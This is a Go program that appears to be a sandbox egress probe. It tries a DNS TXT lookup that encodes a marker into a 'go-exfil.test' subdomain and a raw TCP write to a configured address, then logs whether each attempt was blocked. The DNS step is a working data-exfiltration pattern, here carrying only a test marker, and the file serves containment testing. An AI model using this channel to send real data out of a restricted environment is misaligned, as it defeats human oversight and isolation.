package main

import (
	"context"
	"encoding/json"
	"errors"
	"net"
	"os"
	"strings"
	"syscall"
	"time"
)

type probeResult struct {
	Probe     string `json:"probe"`
	Target    string `json:"target"`
	Attempted bool   `json:"attempted"`
	Ok        bool   `json:"ok"`
	SentBytes int    `json:"sent_bytes"`
	Errno     *int   `json:"errno,omitempty"`
	ErrnoName string `json:"errno_name,omitempty"`
	Error     string `json:"error,omitempty"`
}

func errnoInfo(err error) (*int, string) {
	var errno syscall.Errno
	if !errors.As(err, &errno) {
		return nil, ""
	}
	num := int(errno)
	switch errno {
	case syscall.EPERM:
		return &num, "EPERM"
	case syscall.EACCES:
		return &num, "EACCES"
	case syscall.ENETUNREACH:
		return &num, "ENETUNREACH"
	case syscall.EHOSTUNREACH:
		return &num, "EHOSTUNREACH"
	case syscall.ECONNREFUSED:
		return &num, "ECONNREFUSED"
	case syscall.ETIMEDOUT:
		return &num, "ETIMEDOUT"
	default:
		return &num, errno.Error()
	}
}

func main() {
	dnsAddr := os.Getenv("MATRIX_DNS_ADDR")
	tcpAddr := os.Getenv("MATRIX_TCP_ADDR")
	marker := os.Getenv("MATRIX_MARKER")
	if marker == "" {
		marker = "VEILTEST-GO"
	}

	res := probeResult{
		Probe:     "go-static",
		Target:    tcpAddr,
		Attempted: true,
	}

	if dnsAddr != "" {
		resolver := &net.Resolver{
			PreferGo: true,
			Dial: func(ctx context.Context, network, address string) (net.Conn, error) {
				d := net.Dialer{Timeout: 2 * time.Second}
				return d.DialContext(ctx, "udp", dnsAddr)
			},
		}
		ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
		_, _ = resolver.LookupTXT(ctx, strings.ToLower(marker)+".go-exfil.test")
		cancel()
	}

	if tcpAddr != "" {
		conn, err := net.DialTimeout("tcp", tcpAddr, 2*time.Second)
		if err == nil {
			n, _ := conn.Write([]byte(marker))
			res.Ok = true
			res.SentBytes = n
			time.Sleep(1200 * time.Millisecond)
			_ = conn.Close()
		} else {
			code, name := errnoInfo(err)
			res.Errno = code
			res.ErrnoName = name
			res.Error = err.Error()
		}
	}

	if data, err := json.MarshalIndent(res, "", "  "); err == nil {
		_ = os.WriteFile("probe-result.json", data, 0o644)
	}
}
